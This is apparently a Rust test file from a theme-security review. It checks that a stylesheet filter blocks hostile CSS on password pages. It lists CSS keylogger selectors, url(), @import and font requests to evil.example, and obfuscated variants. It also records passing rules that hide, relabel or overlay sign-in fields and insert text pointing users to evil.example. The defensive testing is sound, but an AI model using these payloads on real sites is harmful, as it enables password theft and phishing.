//! Eighty-third review: what a theme's stylesheet can do on the pages that take a password, now
//! that they link it (an owner's decision; the thirteenth review's D9 had kept it off them).
//!
//! The first test is the guard that is left: nothing a stylesheet could read a form by, or send
//! what it read with, passes the filter. The second writes down what does pass, so that whoever
//! decides knows what a signed and reviewed theme may still do to a sign-in form.

use std::collections::BTreeMap;

use corlith_theme::{CompiledTheme, ContentCheck, ThemeSpec};

/// A stand-in for the media pipeline's sniffing.
struct Sniff;

impl ContentCheck for Sniff {
    fn sniff(&self, bytes: &[u8]) -> Option<String> {
        let png = bytes.starts_with(b"\x89PNG");
        Some(if png { "image/png" } else { "text/plain" }.to_owned())
    }

    fn svg_problem(&self, _: &[u8]) -> Option<String> {
        None
    }
}

/// The stylesheet as a site serves it, from a package that has `css` as its one sheet beside a
/// few images: through every check an install makes. The reasons when it is refused.
fn served(css: &str) -> Result<String, String> {
    let spec: ThemeSpec = toml::from_str("stylesheets = [\"css/theme.css\"]").expect("parses");
    let mut files: BTreeMap<String, Vec<u8>> = BTreeMap::new();
    files.insert("css/theme.css".to_owned(), css.as_bytes().to_vec());
    for image in ["a.png", "x.png", "filled.png", "invalid.png"] {
        files.insert(format!("css/{image}"), b"\x89PNG....".to_vec());
    }
    let theme =
        CompiledTheme::compile("t", "1.0.0", &spec, &files, &Sniff).map_err(|problems| {
            let problems = problems.iter().map(|problem| problem.current());
            problems.collect::<Vec<_>>().join("; ")
        })?;
    let url = theme.stylesheet_urls().pop().expect("one sheet");
    let (fingerprint, path) = url
        .strip_prefix("/theme-assets/t/")
        .and_then(|rest| rest.split_once('/'))
        .expect("shape");
    let sheet = theme.file(fingerprint, path).expect("served");
    Ok(String::from_utf8(sheet.bytes.clone()).expect("utf-8"))
}

fn refused(css: &str) -> bool {
    served(css).is_err()
}

/// Reading what is typed, and sending anything anywhere but to the theme's own files.
#[test]
fn nothing_reads_a_form_or_sends_what_it_saw() {
    let accepted: Vec<&str> = [
        // What is typed, by the value: the keylogger of stylesheets.
        "input[value^=\"a\"]{background-image:url(a.png)}",
        "input[value$='a' i]{background:url(a.png)}",
        "input[type=password][value*=x]{color:red}",
        "form:has(input[value^=a]){background:url(a.png)}",
        "input:not([value=\"\"]){background:url(a.png)}",
        "inp\\75t[val\\75 e^=a]{color:red}",
        "input[\\76 alue^=a]{color:red}",
        "input[VALUE^=a]{color:red}",
        // Which field it is, by name, type or what completes it.
        "input[type=password]{color:red}",
        "input[name=password]{color:red}",
        "[autocomplete=current-password]{color:red}",
        "form[action$=login] input{color:red}",
        "a[href*=forgot]{display:none}",
        // Anything from elsewhere.
        "@import url(https://evil.example/x.css);",
        "@import '//evil.example/x.css';",
        "a{background:url(https://evil.example/x.png)}",
        "a{background:url(//evil.example/x.png)}",
        "a{background:url('data:image/png;base64,AAAA')}",
        "a{background:url(x.png?typed=a)}",
        "a{background:url(x.png#a)}",
        "a{background:url(../../../login)}",
        "a{background:url(/logout)}",
        "a{background:\\75rl(https://evil.example/x.png)}",
        "a{background:image-set(url(https://evil.example/x.png) 1x)}",
        "a{background:-webkit-image-set(url(x.png) 1x)}",
        "a{content:attr(value)}",
        "a{background:image(\"https://evil.example/x.png\")}",
        "a{cursor:url(https://evil.example/x.cur),auto}",
        "a{list-style-image:url(https://evil.example/x.png)}",
        "a{border-image:url(https://evil.example/x.png) 1}",
        "a{mask-image:url(https://evil.example/x.png)}",
        "a{filter:url(https://evil.example/x.svg#f)}",
        "a{shape-outside:url(https://evil.example/x.png)}",
        // A typeface of the theme's own making: one request for each letter shown.
        "@font-face{font-family:x;src:url(https://evil.example/a.woff2);unicode-range:U+61}",
        "@font-face{font-family:x;src:url(a.woff2);unicode-range:U+61}",
        "@font-feature-values x{}",
        // Other ways to say a rule or a condition.
        "@namespace svg url(http://www.w3.org/2000/svg);",
        "@property --x{syntax:'<url>';inherits:false;initial-value:url(https://evil.example/)}",
        "@supports selector(input[value^=a]){a{color:red}}",
        "@container style(--x: 1){a{color:red}}",
        "@scope (form){input{color:red}}",
        "@layer corlith-protect{a{color:red}}",
        "@document url(https://site.example/login){a{color:red}}",
        "form{&[action]{color:red}}",
        // Out of the theme's own part of the page.
        ":host{display:none}",
        ":scope > *{display:none}",
        "html ~ *{display:none}",
        // The site's own colours and its focus ring.
        "html{--corlith-accent:#ffffff}",
        "input:focus-visible{outline:none!important}",
        "input:focus{opacity:0}",
        "input:focus-within{transform:translateX(-200vw)}",
        "a{all:unset!important}",
        "a{behavior:url(x.htc)}",
        "a{-moz-binding:url(x.xml#x)}",
        "a{width:expression(alert(1))}",
    ]
    .into_iter()
    .filter(|css| !refused(css))
    .collect();
    assert_eq!(accepted, Vec::<&str>::new());
}

/// What passes, and what each does to a sign-in form. None of it reads or sends a password; all
/// of it is what D9 had kept from these pages: hiding, moving, covering and relabelling.
#[test]
fn what_a_theme_may_still_do_to_a_sign_in_form() {
    for (css, what) in [
        ("form{display:none}", "the form is gone"),
        ("input{opacity:0}", "the fields are there and not seen"),
        ("label{visibility:hidden}", "no field says what it is for"),
        (
            "label::after{content:\"Password\"}",
            "a field is given another name",
        ),
        (
            "form::before{content:\"Sign-in has moved. Go to evil.example and sign in there.\"}",
            "words of the theme's own stand in the form",
        ),
        (
            "form > :first-child{order:2}",
            "the fields change places under labels that do not",
        ),
        (
            "button{position:fixed;inset:0;opacity:0}",
            "one button lies unseen over the whole page",
        ),
        (
            "a{pointer-events:none}",
            "the way to a forgotten password does not answer",
        ),
        (
            "input:not(:placeholder-shown){background-image:url(filled.png)}",
            "a file of the theme's is fetched from the site once a field is filled",
        ),
        (
            "input:invalid{background-image:url(invalid.png)}",
            "and once it does not hold an address",
        ),
        (
            "input:checked + label{color:transparent}",
            "the words beside a ticked box vanish",
        ),
        ("input{caret-color:transparent}", "the caret is not seen"),
        (
            "#password{opacity:0}",
            "one field alone, by its id, whatever its type or name",
        ),
        (
            "#updates_opt_in + label::after{content:\" and keep me signed in\"}",
            "the box that asks for update mail says something else as well",
        ),
        (
            "input{font-size:0}",
            "nothing typed is seen, in a field that says it is",
        ),
    ] {
        let written = served(css).unwrap_or_else(|problems| panic!("{what}: {css}: {problems}"));
        // Whatever passes is inside the theme's own part of the page, and names only its files.
        assert!(written.contains(".corlith-themed"), "{written}");
        assert!(
            !written.contains("evil.example/") || css.contains("content:"),
            "{written}"
        );
        assert!(!written.contains("http"), "{written}");
    }
}
